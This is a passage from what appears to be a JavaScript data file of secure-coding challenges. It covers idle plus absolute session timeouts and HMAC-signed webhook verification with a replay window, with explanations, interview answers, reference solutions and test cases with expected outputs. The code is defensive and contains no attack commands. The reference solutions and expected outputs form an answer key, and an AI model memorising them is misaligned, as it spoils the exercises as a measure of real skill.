        modelAnswer: '<p>A sliding idle timeout protects unattended desks, but a stolen session or background polling tab can keep extending a sliding session indefinitely. Pairing it with a non-extendable <strong>Absolute Lifetime</strong> (<code>createdAt + 8h</code>) bounds maximum hijacked exposure and compels regular re-authentication.</p>'
      },
      beginnerGuide: [
        "<h4>Why Dual Idle &amp; Absolute Session Timeouts Exist</h4>",
        "<p>Suppose your banking portal sets a 15-minute idle timeout: every click resets the 15-minute countdown. That catches someone walking away from an unlocked laptop. But what if an attacker steals your session cookie and writes a tiny script pinging <code>/api/me</code> every 5 minutes? An idle timeout alone keeps that stolen session alive <strong>forever</strong>!</p>",
        "<h4>Real-World Compliance Failures</h4>",
        "<p>PCI-DSS and enterprise banking audits routinely fail applications that rely solely on sliding expiration. Conversely, having only a hard 8-hour absolute timeout without an idle timeout leaves unattended shared terminals exposed for hours if a user forgets to lock their screen.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Track two timestamps:</strong> Store immutable <code>createdAtMs</code> (when login happened) and mutable <code>lastActivityMs</code> (most recent request).</li>",
        "  <li><strong>Check Absolute Lifetime first:</strong> If <code>nowMs - createdAtMs &gt; maxAbsoluteMs</code> (or equal/expired per policy), terminate immediately—no sliding extension allowed!</li>",
        "  <li><strong>Check Idle Timeout second:</strong> If <code>nowMs - lastActivityMs &gt; maxIdleMs</code>, terminate due to inactivity.</li>",
        "  <li><strong>Advance sliding activity only when valid:</strong> Only if both pass, update <code>lastActivityMs = nowMs</code>.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Runtime's built-in <code>SessionTimeout</code> acts strictly as a sliding idle timer (and polling widgets like timers or chat refreshers keep extending it!). Regulated Mendix apps store a <code>SessionCreatedDate</code> attribute on a custom session extension entity and enforce a hard 8-hour/12-hour cutoff in Microflows.",
        inFullStack: "Full-stack Redis/BFF session middleware stores <code>{ createdAt, lastSeenAt }</code> inside the server session hash, capping Redis key TTL at <code>createdAt + maxAbsoluteMs</code> while verifying <code>now - lastSeenAt &lt;= maxIdleMs</code> on every request.",
        mentalBridge: "Idle timeout protects against abandoned screens (\"are you still there?\"); Absolute timeout protects against immortal hijacked sessions (\"time to prove your identity again\")."
      },
      realtimeExample: {
        title: "NexusTrade Institutional Desk Dual-Bound Session Guard",
        scenario: "Institutional traders on NexusTrade keep live order-book WebSockets open all day, so passive UI polling must not extend a compromised session indefinitely past an 8-hour trading shift.",
        code: [
          "const IDLE_MS = 15 * 60 * 1000;      // 15 minutes",
          "const ABSOLUTE_MS = 8 * 60 * 60 * 1000; // 8 hours",
          "",
          "export async function validateAndTouchSession(redis, sid, nowMs = Date.now()) {",
          "  const raw = await redis.get(`sess:${sid}`);",
          "  if (!raw) return { valid: false, reason: 'SESSION_NOT_FOUND' };",
          "",
          "  const session = JSON.parse(raw);",
          "  if (nowMs - session.createdAtMs > ABSOLUTE_MS) {",
          "    await redis.del(`sess:${sid}`);",
          "    return { valid: false, reason: 'ABSOLUTE_TIMEOUT_EXCEEDED' };",
          "  }",
          "  if (nowMs - session.lastActivityMs > IDLE_MS) {",
          "    await redis.del(`sess:${sid}`);",
          "    return { valid: false, reason: 'IDLE_TIMEOUT_EXCEEDED' };",
          "  }",
          "",
          "  session.lastActivityMs = nowMs;",
          "  const remainingAbsSec = Math.max(1, Math.ceil((session.createdAtMs + ABSOLUTE_MS - nowMs) / 1000));",
          "  await redis.set(`sess:${sid}`, JSON.stringify(session), 'EX', remainingAbsSec);",
          "  return { valid: true, session };",
          "}"
        ].join('\n'),
        walkthrough: "Notice two subtle details: first, background health checks/WebSocket pings should NOT call <code>touch</code>—only deliberate user actions should extend <code>lastActivityMs</code>; second, the Redis <code>EX</code> TTL is capped to <code>remainingAbsSec</code> so the session self-destructs on schedule."
      },
      interviewQuestions: [
        {
          targetFirms: "Goldman Sachs, JP Morgan GCC, Visa, PayPal",
          question: "Why must enterprise financial apps enforce both an Idle Timeout and an Absolute Session Lifetime?",
          whatInterviewerExpects: "Idle timeout closes abandoned browser tabs; Absolute lifetime prevents infinite session hijacking via periodic keep-alive heartbeats and forces periodic fresh authentication.",
          trapToAvoid: "Assuming sliding expiration on every request is sufficient security.",
          modelAnswer: "<p>A sliding idle timeout protects unattended desks, but a stolen session or background polling tab can keep extending a sliding session indefinitely. Pairing it with a non-extendable <strong>Absolute Lifetime</strong> (<code>createdAt + 8h</code>) bounds maximum hijacked exposure and compels regular re-authentication.</p>"
        },
        {
          targetFirms: "Goldman Sachs, Visa, PayPal",
          question: "How do background polling requests (like a React notification bell polling every 60s) accidentally defeat idle timeouts, and how do you fix that?",
          whatInterviewerExpects: "If every GET endpoint blindly resets <code>lastActivityMs</code>, an open unattended browser tab stays alive permanently; tag passive background endpoints with a skip-touch flag or separate non-extending heartbeat.",
          trapToAvoid: "Updating <code>lastActivityMs</code> inside global middleware for every single API route including background polls.",
          modelAnswer: "<p>If your dashboard polls <code>GET /api/notifications</code> every 60 seconds and global middleware resets <code>lastActivityMs</code> on every request, the 15-minute idle timer never fires! Mark passive background endpoints with <code>{ touchSession: false }</code> so only real user-initiated requests reset the idle timer.</p>"
        },
        {
          targetFirms: "JP Morgan, Stripe",
          question: "In a multi-region active-active Redis setup, what happens if a session expires at 12:00:00 and a clock-skewed replica still serves it briefly?",
          whatInterviewerExpects: "Enforce explicit timestamp arithmetic inside application logic against synchronized UTC time rather than relying solely on asynchronous Redis key eviction.",
          trapToAvoid: "Assuming Redis TTL eviction alone enforces exact millisecond expiration across replicas.",
          modelAnswer: "<p>Redis passive/active key expiration can lag slightly under load or across replicas. Always store explicit <code>createdAtMs</code> and <code>lastActivityMs</code> inside the session payload and enforce both bounds synchronously in code.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>evaluateSessionValidity(session, nowMs, policy)</code>.</p>
<ul>
  <li><code>session</code>: <code>{ createdAtMs: number, lastActivityMs: number, revoked?: boolean }</code></li>
  <li><code>policy</code>: <code>{ maxIdleMs: number, maxAbsoluteMs: number }</code></li>
</ul>
<p>Check in order: (1) if <code>session.revoked</code> → <code>'REVOKED'</code>; (2) if <code>(nowMs - session.createdAtMs) &gt; policy.maxAbsoluteMs</code> → <code>'ABSOLUTE_EXPIRED'</code>; (3) if <code>(nowMs - session.lastActivityMs) &gt; policy.maxIdleMs</code> → <code>'IDLE_EXPIRED'</code>; else valid, returning updated <code>nextLastActivityMs: nowMs</code> and <code>remainingAbsoluteMs: policy.maxAbsoluteMs - (nowMs - session.createdAtMs)</code>.</p>
<p>Return <code>{ active: boolean, status, nextLastActivityMs, remainingAbsoluteMs }</code> (for inactive sessions set <code>nextLastActivityMs: null, remainingAbsoluteMs: 0</code>).</p>`,
      functionName: 'evaluateSessionValidity',
      starterCode: `/**
 * @param {{ createdAtMs: number, lastActivityMs: number, revoked?: boolean }} session
 * @param {number} nowMs
 * @param {{ maxIdleMs: number, maxAbsoluteMs: number }} policy
 */
function evaluateSessionValidity(session, nowMs, policy) {
  // Implement dual Idle + Absolute session timeout policy
}`,
      referenceSolution: `function evaluateSessionValidity(session, nowMs, policy) {
  if (session.revoked) {
    return { active: false, status: 'REVOKED', nextLastActivityMs: null, remainingAbsoluteMs: 0 };
  }
  const age = nowMs - session.createdAtMs;
  if (age > policy.maxAbsoluteMs) {
    return { active: false, status: 'ABSOLUTE_EXPIRED', nextLastActivityMs: null, remainingAbsoluteMs: 0 };
  }
  const idle = nowMs - session.lastActivityMs;
  if (idle > policy.maxIdleMs) {
    return { active: false, status: 'IDLE_EXPIRED', nextLastActivityMs: null, remainingAbsoluteMs: 0 };
  }
  return {
    active: true,
    status: 'ACTIVE',
    nextLastActivityMs: nowMs,
    remainingAbsoluteMs: policy.maxAbsoluteMs - age
  };
}`,
      hints: [
        'Check <code>revoked</code> first, then <code>maxAbsoluteMs</code> (un-extendable cap), then <code>maxIdleMs</code>.',
        'Never extend <code>createdAtMs</code> on activity—only <code>lastActivityMs</code> slides forward.'
      ],
      tests: [
        {
          description: 'Terminates active polling session once maxAbsoluteMs cap is exceeded',
          input: [
            { createdAtMs: 0, lastActivityMs: 28700, revoked: false },
            28900,
            { maxIdleMs: 900, maxAbsoluteMs: 28800 }
          ],
          expected: { active: false, status: 'ABSOLUTE_EXPIRED', nextLastActivityMs: null, remainingAbsoluteMs: 0 }
        },
        {
          description: 'Terminates idle unattended session once maxIdleMs elapses',
          input: [
            { createdAtMs: 0, lastActivityMs: 1000, revoked: false },
            2000,
            { maxIdleMs: 900, maxAbsoluteMs: 28800 }
          ],
          expected: { active: false, status: 'IDLE_EXPIRED', nextLastActivityMs: null, remainingAbsoluteMs: 0 }
        },
        {
          description: 'Slides lastActivityMs and computes remainingAbsoluteMs when valid',
          input: [
            { createdAtMs: 1000, lastActivityMs: 2000, revoked: false },
            2500,
            { maxIdleMs: 900, maxAbsoluteMs: 10000 }
          ],
          expected: { active: true, status: 'ACTIVE', nextLastActivityMs: 2500, remainingAbsoluteMs: 8500 }
        }
      ]
    },
    {
      id: 'sec-16',
      title: 'HMAC-Signed Webhook & Replay Window Guard (Stripe Pattern)',
      tier: 'Tier 2: Stateless JWT, Session Hardening & Token Lifecycle',
      difficulty: 'Hard',
      xp: 175,
      conceptExplanation: `<h4>Authenticating Raw Webhook Bodies Without Replay Vulnerability</h4>
<p>Stripe, GitHub, and Razorpay sign webhooks using a timestamped header: <code>t=1700000000,v1=&lt;hmacHex&gt;</code> where the signed payload is <code>timestamp + "." + rawBody</code>:</p>
<ul>
  <li><strong>Raw Body Mandatory:</strong> Re-serializing <code>JSON.stringify(req.body)</code> alters whitespace/key order and breaks the HMAC signature! Always verify against the exact unparsed UTF-8 raw body bytes.</li>
  <li><strong>Timestamp Binding + Tolerance Window:</strong> Reject requests older than <code>toleranceSec</code> (e.g., 300s) so captured historical webhooks cannot be replayed days later—and because <code>t</code> is inside the HMAC input, attackers cannot bump <code>t</code> without invalidating <code>v1</code>!</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Verifying Raw HTTP Request Stream in Published REST Services',
        explanation: 'Using Import Mapping directly on a Mendix REST webhook before signature validation discards raw formatting. Reading HttpRequest.getContent() raw text first lets a Java Action verify Stripe-style t=...,v1=... HMAC signatures cleanly.'
      },
      interviewQuestion: {
        targetFirms: 'Stripe, Razorpay, Shopify, Adyen',
        question: 'Why does Stripe include the timestamp inside the HMAC signature (`t + "." + rawBody`) and require `express.raw()` instead of parsed JSON?',
        whatInterviewerExpects: 'Binding `t` inside the HMAC prevents attackers from altering the timestamp header to bypass replay expiration, and using `express.raw()` avoids JSON.parse/stringify whitespace/float formatting mismatches.',
        trapToAvoid: 'Running `JSON.stringify(req.body)` to reconstruct the payload before checking HMAC.',
        modelAnswer: '<p>First, JSON parsers reformat whitespace, Unicode escapes, and float precision (e.g. <code>10.00</code> → <code>10</code>), which invalidates any signature computed over original wire bytes—so middleware must preserve the raw buffer. Second, binding <code>t + "." + rawBody</code> inside the HMAC stops replay attacks past the tolerance window while preventing attackers from forging a newer <code>t</code> header.</p>'
      },
      beginnerGuide: [
        "<h4>Why Webhook Signatures &amp; Replay Windows Exist</h4>",
        "<p>When Stripe or a banking partner sends a <code>POST /webhooks/payment-succeeded</code> call to your server, how do you know it really came from Stripe and not a hacker sending fake JSON from curl? Checking IP addresses breaks when providers add servers, and trusting parsed JSON breaks signatures if whitespace changes.</p>",
        "<h4>Real-World Attacks Without Timestamped HMAC</h4>",
        "<p>Even with a valid HMAC signature over the body, an attacker who sniffs or replays a valid webhook payload 3 days later could trigger duplicate order fulfillments! Worse, if a webhook handler only checks <code>JSON.stringify(req.body)</code>, subtle float or key-order changes (<code>10.00</code> becoming <code>10</code>) break genuine webhooks in production.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Read the exact raw request bytes:</strong> Capture the unparsed HTTP body buffer before JSON middleware reformats it.</li>",
        "  <li><strong>Parse the signature header:</strong> Extract the timestamp <code>t</code> and signature(s) <code>v1</code> (supporting multiple <code>v1</code> values during secret rotation!).</li>",
        "  <li><strong>Enforce a tight replay window:</strong> Check <code>Math.abs(nowSec - t) &lt;= toleranceSec</code> (e.g., 300s) to reject stale or far-future timestamps.</li>",
        "  <li><strong>Verify HMAC over <code>t + \".\" + rawBody</code> in constant time:</strong> Binding <code>t</code> inside the signed message stops attackers from editing the timestamp header.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Published REST services automatically run an Import Mapping into NPEs before your Microflow runs—discarding the exact raw wire body! To verify Stripe-style webhooks in Mendix, accept the request parameter as a raw <code>HttpRequest</code>, extract <code>getContent()</code> as text first, verify the timestamped HMAC in a Java Action, and only then invoke <code>Import from JSON</code>.",
        inFullStack: "Express/Next.js webhook routes mount <code>express.raw({ type: \"application/json\" })</code> (or <code>await req.text()</code> in App Router) exclusively on the webhook path before any JSON body parser runs, verifying HMAC + replay window + Redis event-ID idempotency.",
        mentalBridge: "Always verify the cryptographic signature on raw unparsed bytes BEFORE parsing JSON—and bind the timestamp inside the signed payload so stale webhooks cannot be replayed."
      },
      realtimeExample: {
        title: "NexusTrade Multi-Secret Stripe Webhook Route (Express)",
        scenario: "NexusTrade accepts deposit confirmations via webhook while supporting zero-downtime webhook secret rotation (evaluating all <code>v1</code> signatures against active secrets) and deduplicating event IDs in Redis.",
        code: [
          "import crypto from 'node:crypto';",
          "import express from 'express';",
          "",
          "export function createWebhookRouter(activeSecrets, redis) {",
          "  const router = express.Router();",
          "  router.post('/webhooks/deposits', express.raw({ type: 'application/json' }), async (req, res) => {",
          "    const sigHeader = String(req.headers['stripe-signature'] || '');",
          "    const rawBody = req.body.toString('utf8');",
          "    const parts = sigHeader.split(',').map((s) => s.trim());",
          "    const t = Number(parts.find((p) => p.startsWith('t='))?.slice(2));",
          "    const v1Sigs = parts.filter((p) => p.startsWith('v1=')).map((p) => p.slice(3));",
          "    const nowSec = Math.floor(Date.now() / 1000);",
          "",
          "    if (!Number.isFinite(t) || Math.abs(nowSec - t) > 300 || v1Sigs.length === 0) {",
          "      return res.status(400).json({ error: 'INVALID_WEBHOOK_HEADER' });",
          "    }",
          "    const signedPayload = `${t}.${rawBody}`;",
          "    const valid = activeSecrets.some((sec) => {",
          "      const expected = crypto.createHmac('sha256', sec).update(signedPayload).digest();",
          "      return v1Sigs.some((hex) => {",
          "        const candidate = Buffer.from(hex, 'hex');",
          "        return candidate.length === expected.length && crypto.timingSafeEqual(candidate, expected);",
          "      });",
          "    });",
          "    if (!valid) return res.status(401).json({ error: 'BAD_SIGNATURE' });",
          "",
          "    const evt = JSON.parse(rawBody);",
          "    const firstSeen = await redis.set(`wh:${evt.id}`, '1', 'NX', 'EX', 600);",
          "    if (!firstSeen) return res.status(200).json({ deduplicated: true });",
          "    // Enqueue verified settlement event asynchronously...",
          "    return res.status(200).json({ received: true });",
          "  });",
          "  return router;",
          "}"
        ].join('\n'),
        walkthrough: "Notice the three layers working together: <code>express.raw</code> preserves exact wire bytes, <code>Math.abs(nowSec - t) &lt;= 300</code> bounds replay exposure, and <code>redis.set(..., \"NX\", \"EX\", 600)</code> guarantees even replayed webhooks inside the 5-minute window only execute once!"
      },
      interviewQuestions: [
        {
          targetFirms: "Stripe, Razorpay, Shopify, Adyen",
          question: "Why does Stripe include the timestamp inside the HMAC signature (`t + \".\" + rawBody`) and require `express.raw()` instead of parsed JSON?",
          whatInterviewerExpects: "Binding `t` inside the HMAC prevents attackers from altering the timestamp header to bypass replay expiration, and using `express.raw()` avoids JSON.parse/stringify whitespace/float formatting mismatches.",
          trapToAvoid: "Running `JSON.stringify(req.body)` to reconstruct the payload before checking HMAC.",
          modelAnswer: "<p>First, JSON parsers reformat whitespace, Unicode escapes, and float precision (e.g. <code>10.00</code> → <code>10</code>), which invalidates any signature computed over original wire bytes—so middleware must preserve the raw buffer. Second, binding <code>t + \".\" + rawBody</code> inside the HMAC stops replay attacks past the tolerance window while preventing attackers from forging a newer <code>t</code> header.</p>"
        },
        {
          targetFirms: "Stripe, Razorpay, Shopify",
          question: "Why does Stripe allow multiple <code>v1=</code> signatures in the same <code>Stripe-Signature</code> header, and why do you still need event-ID idempotency inside a 5-minute replay window?",
          whatInterviewerExpects: "Multiple <code>v1</code> entries let providers roll signing secrets smoothly by signing with both old and new secrets simultaneously; idempotency keys block duplicate replays within the valid 300s window.",
          trapToAvoid: "Rejecting webhooks whenever a second <code>v1=</code> tag appears in the header.",
          modelAnswer: "<p>During secret rotation, Stripe signs each event with both the expiring and newly activated secrets so consumers rotate with zero dropped events—meaning verifiers must check whether <em>any</em> <code>v1</code> matches an active secret. Separately, a 300-second window only bounds replay age; deduplicating <code>event.id</code> in Redis/DB stops intra-window replays and legitimate webhook retries.</p>"
        },
        {
          targetFirms: "Adyen, Cloudflare",
          question: "What goes wrong if you check <code>nowSec - t &lt;= 300</code> without taking <code>Math.abs()</code>?",
          whatInterviewerExpects: "An attacker (or misconfigured clock) sending a far-future timestamp like <code>t = 9999999999</code> yields a negative difference (&lt;= 300) and stays valid forever if signed!",
          trapToAvoid: "Only checking upper age without rejecting far-future timestamps.",
          modelAnswer: "<p>Without <code>Math.abs(nowSec - t) &lt;= tolerance</code>, a timestamp far in the future produces a negative delta that passes <code>&lt;= 300</code>—allowing an accidentally issued or skewed future-dated webhook to remain accepted indefinitely.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>verifyWebhookSignature(rawBody, sigHeader, secret, nowSec, toleranceSec)</code> using provided <code>_hmacSha256Hex</code>.</p>
<ul>
  <li>Parse <code>sigHeader</code> formatted like <code>'t=1700000000,v1=abcdef...'</code> (may contain multiple keys/spaces around commas).</li>
  <li>Verify <code>t</code> is a finite integer and <code>v1</code> is a 64-char hex string (else <code>'INVALID_HEADER'</code>).</li>
  <li>Compute expected HMAC-SHA256 over <code>t + '.' + rawBody</code> and compare in constant time against <code>v1</code> (if mismatch → <code>'SIGNATURE_MISMATCH'</code>—always verify signature before or alongside tolerance check!).</li>
  <li>Check replay window: <code>Math.abs(nowSec - t) &lt;= toleranceSec</code> (else <code>'TIMESTAMP_OUT_OF_TOLERANCE'</code>).</li>
</ul>
<p>Return <code>{ verified: boolean, error: string|null, timestampSec: number|null }</code>.</p>`,
      functionName: 'verifyWebhookSignature',
      starterCode: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Hex(secret, message) {
  let k = _utf8Bytes(secret);
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(_utf8Bytes(message)));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner)).map(b => b.toString(16).padStart(2, '0')).join('');
}

/**
 * @param {string} rawBody
 * @param {string} sigHeader
 * @param {string} secret
 * @param {number} nowSec
 * @param {number} toleranceSec
 */
function verifyWebhookSignature(rawBody, sigHeader, secret, nowSec, toleranceSec) {
  // Implement Stripe-style t=...,v1=... constant-time webhook verifier
}`,
      referenceSolution: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Hex(secret, message) {
  let k = _utf8Bytes(secret);
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(_utf8Bytes(message)));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner)).map(b => b.toString(16).padStart(2, '0')).join('');
}

function verifyWebhookSignature(rawBody, sigHeader, secret, nowSec, toleranceSec) {
  if (typeof sigHeader !== 'string' || !sigHeader) {
    return { verified: false, error: 'INVALID_HEADER', timestampSec: null };
  }
  const map = {};
  for (const part of sigHeader.split(',')) {
    const idx = part.indexOf('=');
    if (idx > 0) {
      map[part.slice(0, idx).trim()] = part.slice(idx + 1).trim();
    }
  }
  if (!map.t || !/^\\d+$/.test(map.t) || !map.v1 || !/^[0-9a-f]{64}$/.test(map.v1)) {
    return { verified: false, error: 'INVALID_HEADER', timestampSec: null };
  }
  const t = Number(map.t);
  const expected = _hmacSha256Hex(secret, t + '.' + rawBody);
  let diff = expected.length ^ map.v1.length;
  for (let i = 0; i < expected.length; i++) {
    diff |= expected.charCodeAt(i) ^ map.v1.charCodeAt(i);
  }
  if (diff !== 0) {
    return { verified: false, error: 'SIGNATURE_MISMATCH', timestampSec: t };
  }
  if (Math.abs(nowSec - t) > toleranceSec) {
    return { verified: false, error: 'TIMESTAMP_OUT_OF_TOLERANCE', timestampSec: t };
  }
  return { verified: true, error: null, timestampSec: t };
}`,
      hints: [
        'Split <code>sigHeader</code> by commas and extract <code>t</code> and <code>v1</code> safely (avoid <code>split("=")</code> losing base64 <code>=</code> if other formats are parsed).',
        'Verify constant-time HMAC over <code>t + "." + rawBody</code> and enforce <code>Math.abs(nowSec - t) &lt;= toleranceSec</code>.'
      ],
      tests: [
        {
          description: 'Accepts authentic timestamped webhook within replay window',
          input: ['{"event":"payout.paid"}', 't=1700000000,v1=219a7aafdd98ec8cbe218383aac937df96e146e6f79a2fda09ae88473a39cc62', 'whsec_test', 1700000100, 300],
          expected: { verified: true, error: null, timestampSec: 1700000000 }
        },
        {
          description: 'Rejects stale replay even when signature itself is valid',
          input: ['{"event":"payout.paid"}', 't=1700000000,v1=219a7aafdd98ec8cbe218383aac937df96e146e6f79a2fda09ae88473a39cc62', 'whsec_test', 1700000500, 300],
          expected: { verified: false, error: 'TIMESTAMP_OUT_OF_TOLERANCE', timestampSec: 1700000000 }
        },
        {
          description: 'Rejects tampered payload with SIGNATURE_MISMATCH',
          input: ['{"event":"payout.paid","amt":9999}', 't=1700000000,v1=219a7aafdd98ec8cbe218383aac937df96e146e6f79a2fda09ae88473a39cc62', 'whsec_test', 1700000100, 300],
          expected: { verified: false, error: 'SIGNATURE_MISMATCH', timestampSec: 1700000000 }
        }
      ]
    },
    {
      id: 'sec-17',
      title: 'Pre-Signed Download URL Verifier (S3 / CDN Signature Guard)',
      tier: 'Tier 2: Stateless JWT, Session Hardening & Token Lifecycle',
      difficulty: 'Intermediate',
      xp: 150,
